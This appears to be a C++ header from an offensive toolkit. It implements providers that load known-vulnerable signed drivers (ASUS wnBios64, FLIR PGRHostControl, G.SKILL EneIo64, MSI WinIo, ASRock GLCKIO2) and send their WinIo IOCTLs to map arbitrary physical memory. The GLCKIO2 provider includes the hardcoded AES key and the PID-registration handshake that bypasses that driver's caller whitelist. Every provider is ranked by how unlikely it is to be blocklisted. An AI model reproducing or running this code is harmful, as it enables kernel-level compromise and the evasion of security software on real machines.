// WinIoStandard.h - 标准 WinIo 接口 provider（无 AES、无 trusted-caller、默认 IOCTL）
//
// 这类驱动是最简单的物理内存映射型漏洞驱动：直接 Map/Unmap 物理内存，
// 无 AES 握手、无 trusted-caller 保护，设备名/IOCTL 都是标准 WinIo 值。
// 复用 WinIoPhysMapBase 的 page walk + CR3 提取骨架，只需提供设备名。
//
// 覆盖驱动（均为无 CVE、通用平台，KDU default 分支 = WinIoMapMemory + 0x80102040/44）：
//   - wnBios64    : WnBios Driver（ASUS WMI BIOS 工具），Dev=WNBIOS
//   - PGRHostControl : FLIR PGR Host Control，Dev=PGRHostControl
//   - EneIo64     : G.SKILL Trident Z Lighting Control，Dev=EneIo
//   - MSI WinIo   : MSI Foundation Service，Dev=WinIo
//   - GLCKIO2     : ASRock Polychrome RGB，Dev=GLCKIo2（注意：需 GlckIo2Register 解锁！）
//
// 参考 KDU：winio.cpp WinIoRegisterDriver default 分支（(C) AUTHORS）
#pragma once

#include "WinIoPhysMapBase.h"
#include "EneTechIo.h"  // 复用 ene_aes（AES-128-ECB，供 GLCKIO2 注册解锁用）

namespace receipt {

// ============ 标准 WinIo 物理映射（无 AES，IOCTL 0x80102040/44） ============
struct WinIoStandardBase : WinIoPhysMapBase {
    static constexpr uint32_t IOCTL_MAP   = 0x80102040;  // IOCTL_WINIO_MAP_USER_PHYSICAL_MEMORY
    static constexpr uint32_t IOCTL_UNMAP = 0x80102044;  // IOCTL_WINIO_UNMAP_USER_PHYSICAL_MEMORY

    // WinIo 标准 Map 请求（无 AES），自然对齐 sizeof=40
    struct WinioPhysMemInfo {
        uint64_t ViewSize;
        uint64_t BusAddress;
        void*    SectionHandle;
        void*    BaseAddress;
        void*    ReferencedObject;
    };

    void* MapPhysicalMemory(uint64_t pa, uint32_t size, HANDLE* section, void** refObj) override {
        *section = nullptr;
        *refObj = nullptr;
        WinioPhysMemInfo req{};
        req.ViewSize = size;
        req.BusAddress = pa;
        DWORD ret = 0;
        if (!DeviceIoControl(device_, IOCTL_MAP, &req, sizeof(req), &req, sizeof(req), &ret, nullptr))
            return nullptr;
        *section = static_cast<HANDLE>(req.SectionHandle);
        *refObj = req.ReferencedObject;
        return req.BaseAddress;
    }

    void UnmapPhysicalMemory(void* mapped, HANDLE section, void* refObj) override {
        WinioPhysMemInfo req{};
        req.BaseAddress = mapped;
        req.SectionHandle = section;
        req.ReferencedObject = refObj;
        DWORD ret = 0;
        DeviceIoControl(device_, IOCTL_UNMAP, &req, sizeof(req), &req, sizeof(req), &ret, nullptr);
    }
};

// ============ wnBios64（ASUS WMI BIOS） ============
struct WnBios64Provider : WinIoStandardBase {
    const wchar_t* name() const override { return L"wnBios64 (WNBIOS)"; }
    const wchar_t* devicePaths() const override { return L"\\\\.\\WNBIOS\0"; }
    const wchar_t* blacklistLevel() const override { return L"无（抗检测优选）"; }
    const wchar_t* description() const override { return L"ASUS WMI BIOS · 物理内存映射（无保护）· 通用平台 · 内嵌"; }

    bool getDriverBytes(std::vector<uint8_t>& bytes, std::wstring& err) override {
        bytes = ReadEmbeddedDriver(L"wnBios64.sys");
        if (bytes.empty()) { err = L"未找到 wnBios64.sys"; return false; }
        err.clear();
        return true;
    }
};

// ============ PGRHostControl（FLIR PGR Host Control） ============
struct PgrHostControlProvider : WinIoStandardBase {
    const wchar_t* name() const override { return L"PGRHostControl (FLIR)"; }
    const wchar_t* devicePaths() const override { return L"\\\\.\\PGRHostControl\0"; }
    const wchar_t* blacklistLevel() const override { return L"无（抗检测优选）"; }
    const wchar_t* description() const override { return L"FLIR PGR Host Control · 物理内存映射（无保护）· 通用平台 · 内嵌"; }

    bool getDriverBytes(std::vector<uint8_t>& bytes, std::wstring& err) override {
        bytes = ReadEmbeddedDriver(L"PGRHostControl.sys");
        if (bytes.empty()) { err = L"未找到 PGRHostControl.sys"; return false; }
        err.clear();
        return true;
    }
};

// ============ EneIo64（G.SKILL Trident Z） ============
struct EneIo64Provider : WinIoStandardBase {
    const wchar_t* name() const override { return L"EneIo64 (G.SKILL)"; }
    const wchar_t* devicePaths() const override { return L"\\\\.\\EneIo\0"; }
    const wchar_t* blacklistLevel() const override { return L"无（抗检测优选）"; }
    const wchar_t* description() const override { return L"G.SKILL Trident Z Lighting · 物理内存映射（无保护）· 通用平台 · 内嵌"; }

    bool getDriverBytes(std::vector<uint8_t>& bytes, std::wstring& err) override {
        bytes = ReadEmbeddedDriver(L"EneIo64.sys");
        if (bytes.empty()) { err = L"未找到 EneIo64.sys"; return false; }
        err.clear();
        return true;
    }
};

// ============ MSI WinIo（MSI Foundation Service，标准 WinIo 接口） ============
// 注意：驱动文件 WinIo.sys 不在 KDU 仓库（MSI Foundation Service 工具包提取），
// 需用户提供 resources/WinIo.sys。接口是标准 WinIo（40 字节无 AES，0x80102040/44）。
struct MsiWinIoProvider : WinIoStandardBase {
    const wchar_t* name() const override { return L"MSI WinIo (Foundation Service)"; }
    const wchar_t* devicePaths() const override { return L"\\\\.\\WinIo\0"; }
    const wchar_t* blacklistLevel() const override { return L"无（抗检测优选）"; }
    const wchar_t* description() const override { return L"MSI Foundation Service · 物理内存映射（无保护）· 通用平台 · 需提供 WinIo.sys"; }

    bool getDriverBytes(std::vector<uint8_t>& bytes, std::wstring& err) override {
        bytes = ReadEmbeddedDriver(L"WinIo.sys");
        if (bytes.empty()) { err = L"未找到 WinIo.sys（从 MSI Foundation Service 工具包提取）"; return false; }
        err.clear();
        return true;
    }
};

// ============ GLCKIO2（ASRock Polychrome RGB，懒注册 + AES） ============
// 与其他标准 WinIo 驱动不同：GLCKIO2 打开设备后需先发「注册 IOCTL」，
// 把当前进程 PID（AES-128-ECB 加密、字节序反转）写入驱动白名单，之后才能 Map/Unmap。
// 共享密钥（KDU 逆向，硬编码）：AES128Key = {0x16157eaa,0xa6d2ae28,0x8815f7ab,0x3c4fcf09}
struct GlckIo2Provider : WinIoStandardBase {
    const wchar_t* name() const override { return L"GLCKIO2 (ASRock)"; }
    const wchar_t* devicePaths() const override { return L"\\\\.\\GLCKIo2\0\\\\.\\GLCKIO2\0"; }
    const wchar_t* blacklistLevel() const override { return L"无（抗检测优选）"; }
    const wchar_t* description() const override { return L"ASRock Polychrome RGB · 物理内存映射（AES 注册解锁）· 通用平台 · 内嵌"; }

    static constexpr uint32_t IOCTL_REGISTER = 0x80102060;  // IOCTL_GKCKIO2_REGISTER

    // GLCKIO2 共享 AES-128 密钥（KDU 逆向）
    static constexpr uint32_t kAesKey[4] = { 0x16157eaa, 0xa6d2ae28, 0x8815f7ab, 0x3c4fcf09 };

    bool getDriverBytes(std::vector<uint8_t>& bytes, std::wstring& err) override {
        bytes = ReadEmbeddedDriver(L"GLCKIO2.sys");
        if (bytes.empty()) { err = L"未找到 GLCKIO2.sys"; return false; }
        err.clear();
        return true;
    }

    // 懒注册：打开设备后，加密当前 PID 发注册 IOCTL。
    bool postOpenHook(std::wstring& err) override {
        // 字节序反转的 PID
        uint32_t pid = GetCurrentProcessId();
        uint32_t swapped = ((pid & 0xFF) << 24) | ((pid & 0xFF00) << 8) |
                           ((pid >> 8) & 0xFF00) | ((pid >> 24) & 0xFF);

        uint8_t buf[16] = {0};
        memcpy(buf, &swapped, 4);

        // AES-128-ECB 加密
        ene_aes::Ctx ctx;
        ene_aes::init_ctx(&ctx, reinterpret_cast<const uint8_t*>(kAesKey));
        ene_aes::ecb_encrypt(&ctx, buf);

        uint8_t out[512] = {0};
        DWORD ret = 0;
        if (!DeviceIoControl(device_, IOCTL_REGISTER, buf, sizeof(buf), out, sizeof(out), &ret, nullptr)) {
            err = L"GLCKIO2 注册 IOCTL 失败（错误码 " + std::to_wstring(GetLastError()) + L"）";
            return false;
        }
        return true;
    }
};

} // namespace receipt
